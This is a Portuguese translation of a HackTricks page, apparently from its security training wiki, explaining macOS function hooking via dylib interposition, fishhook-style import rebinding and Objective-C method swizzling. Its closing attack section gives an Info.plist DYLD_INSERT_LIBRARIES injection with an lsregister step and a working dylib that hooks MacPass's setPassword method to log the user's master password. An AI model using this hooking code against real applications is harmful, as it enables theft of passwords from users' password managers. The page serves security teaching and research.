# <span class="translation-source-anchor" id="macos-function-hooking"></span>Interceptação de funções no macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Interposição de funções

Crie uma **dylib** com uma seção **`__interpose` (`__DATA___interpose`)** (ou uma seção sinalizada com **`S_INTERPOSING`**) contendo tuplas de **ponteiros de função** que apontem para as funções **originais** e as funções **substitutas** .

Em seguida, **injete** a dylib usando **`DYLD_INSERT_LIBRARIES`** (a interposição precisa ocorrer antes de o app principal ser carregado). Obviamente, [as **restrições** aplicadas ao uso de **`DYLD_INSERT_LIBRARIES`** também se aplicam aqui](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Interpor printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> A variável de ambiente **`DYLD_PRINT_INTERPOSING`** pode ser usada para depurar a interposição e exibirá o processo de interposição.

Observe também que **a interposição ocorre entre o processo e as bibliotecas carregadas**; ela não funciona com o cache de bibliotecas compartilhadas.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Interposição dinâmica

Agora também é possível interpor uma função dinamicamente usando a função **`dyld_dynamic_interpose`**. Isso permite interpor uma função **programaticamente** em **tempo de execução** , em vez de fazê-lo apenas desde o **início**.

Basta indicar as **tuplas** da **função a substituir e da função substituta** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Substituição na tabela de importação (estilo fishhook)

Se você já tem execução de código **dentro do processo** e quer interceptar uma **função C importada** sem reiniciar o alvo, uma técnica muito comum é a **reassociação de símbolos** (popularizada pelo **`fishhook`**).

Em vez de usar a seção **`__interpose`** , essa técnica percorre os metadados do Mach-O (`__LINKEDIT` -> tabela de símbolos indiretos -> `__la_symbol_ptr` / `__nl_symbol_ptr`) e **sobrescreve o slot de importação** usado pela imagem atual. Isso é muito útil para interceptar funções em um processo **já em execução** ou para interceptar **apenas uma imagem** com **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Isso afeta apenas chamadas que realmente passam por um **ponteiro de importação**. Se a função-alvo for **chamada diretamente dentro da mesma imagem**, não há slot importado para reescrever; portanto, essa técnica não detectará esse ponto de chamada.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

Nas versões recentes do macOS, muitos alvos de reassociação não estão mais em páginas **`__DATA`** graváveis. Normalmente, os mecanismos de reassociação precisam tornar **`__DATA_CONST`** gravável temporariamente antes de corrigir o ponteiro. Além disso, no Apple Silicon / **`arm64e`** , espere encontrar ponteiros autenticados e indirection adicional em **`__AUTH_CONST.__auth_got`**; assim, um mecanismo de reassociação que examine apenas as seções clássicas de ponteiros de símbolos lazy/non-lazy pode não detectar alguns pontos de chamada.<sup>[[3]](#references)</sup>

> [!CAUTION]
> A ABI **`arm64e`** usa **Autenticação de Ponteiros (PAC)** em muitos ponteiros de função. Escritas cegas em ponteiros que funcionavam em processadores Intel podem interromper um ponto de chamada no Apple Silicon. Ao escrever seu próprio mecanismo de reassociação ou interceptor inline, esteja preparado para usar auxiliares de **`<ptrauth.h>`** , como **`ptrauth_sign_unauthenticated`** ou **`ptrauth_auth_and_resign`** e faça testes específicos em alvos **`arm64e`** .

Para obter mais detalhes sobre **`__AUTH`**, **`__AUTH_CONST`** e **`__auth_got`**, consulte [esta página](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Swizzling de métodos

Em Objective-C, é assim que um método é chamado: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

São necessários o **objeto**, o **método** e os **parâmetros**. E, quando um método é chamado, uma **mensagem é enviada** usando a função **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

O objeto é **`someObject`**, o método é **`@selector(method1p1:p2:)`** e os argumentos são **value1**, **value2**.

Seguindo as estruturas do objeto, é possível chegar a um **array de métodos** , onde os **nomes** e os **ponteiros** para o código dos métodos estão **localizados**.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Observe que, como os métodos e as classes são acessados com base em seus nomes, essas informações são armazenadas no binário. Portanto, é possível recuperá-las com `otool -ov </path/bin>` ou [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Acessando os métodos brutos

É possível acessar informações dos métodos, como nome, número de parâmetros ou endereço, como no exemplo a seguir:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Swizzling de métodos com method_exchangeImplementations

A função **`method_exchangeImplementations`** permite **alterar** o **endereço** da **implementação** de **uma função pela outra**.

> [!CAUTION]
> Assim, quando uma função é chamada, **a outra é executada**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Nesse caso, se o **código de implementação do método legítimo** **verificar** o **nome** do **método** , poderá **detectar** esse swizzling e impedir sua execução.
>
> A técnica a seguir não tem essa limitação.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Swizzling de métodos com method_setImplementation

O formato anterior é estranho porque você está trocando entre si as implementações de dois métodos. Usando a função **`method_setImplementation`** , você pode **alterar** a **implementação** de um **método pela do outro**.

Lembre-se apenas de **armazenar o endereço da implementação original** se for chamá-la a partir da nova implementação antes de sobrescrevê-la, pois depois será muito mais difícil localizar esse endereço.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Metodologia de ataque por hooking

Nesta página, foram discutidas diferentes maneiras de fazer hooking de funções. No entanto, elas envolviam **executar código dentro do processo a ser atacado**.

Para fazer isso, a técnica mais fácil é injetar uma [Dyld por meio de variáveis de ambiente ou sequestro](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). No entanto, acho que isso também poderia ser feito por meio de [injeção de Dylib em processos](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

No entanto, ambas as opções são **limitadas** a binários/processos **desprotegidos** . Confira cada técnica para saber mais sobre as limitações.

No entanto, um ataque de hooking de função é muito específico; um invasor fará isso para **roubar informações confidenciais de dentro de um processo** (caso contrário, bastaria realizar um ataque de injeção de processo). E essas informações confidenciais podem estar localizadas em aplicativos baixados pelo usuário, como o MacPass.

Assim, o vetor de ataque seria encontrar uma vulnerabilidade ou remover a assinatura do aplicativo e injetar a variável de ambiente **`DYLD_INSERT_LIBRARIES`** por meio do Info.plist do aplicativo, adicionando algo como:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

e então **registrar novamente** o aplicativo:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Adicione a essa biblioteca o código de hooking para exfiltrar as informações: senhas, mensagens...

> [!CAUTION]
> Observe que, nas versões mais recentes do macOS, se você **remover a assinatura** do binário do aplicativo e ele já tiver sido executado, o macOS **não executará mais o aplicativo** .

#### <span class="translation-source-anchor" id="library-example"></span>Exemplo de biblioteca

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Substituição de métodos - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: uma biblioteca que simplifica o processo de religação dinâmica de símbolos em binários Mach-O](https://github.com/facebook/fishhook)
- [3] [Autenticação de ponteiros — documentação do Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


